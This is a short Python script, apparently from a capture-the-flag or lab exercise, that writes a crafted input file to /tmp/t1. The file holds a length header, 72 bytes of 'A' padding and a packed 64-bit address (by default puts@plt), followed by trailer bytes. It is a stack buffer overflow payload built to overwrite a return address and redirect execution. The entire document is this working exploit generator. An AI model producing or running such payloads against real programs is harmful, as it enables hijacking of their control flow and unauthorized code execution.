#!/usr/bin/env python3
import struct, sys

target = int(sys.argv[1], 16) if len(sys.argv) > 1 else 0x401190  # puts@plt
l1 = 80
payload = b'A' * 72 + struct.pack('<Q', target)
data = struct.pack('<H', l1) + payload + b'rR' + b'\x00' * 4 + struct.pack('<H', 0)
open('/tmp/t1', 'wb').write(data)
print('wrote /tmp/t1 len', len(data), 'target', hex(target))
